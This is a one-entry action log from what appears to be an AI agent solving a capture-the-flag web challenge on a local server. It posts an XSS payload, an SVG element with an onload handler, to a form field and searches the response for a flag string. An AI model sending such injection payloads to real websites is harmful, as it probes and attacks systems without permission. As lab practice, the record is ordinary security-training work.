# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 完整读取SVG payload响应体检查隐藏flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否含flag字符串或HTML注释中的隐藏内容","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"POST","post-params":"name=\u003csvg/onload=throw('XSS')\u003e","redirect-times":3,"regexp-match":"(?i)(flag|\\{[a-z0-9_-]+\\})","show-request":"no","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"完整读取SVG payload响应体检查隐藏flag","identifier":"svg_payload_flag_check","next_movements":[{"id":"svg_payload_flag_check","op":"doing"}]}
```

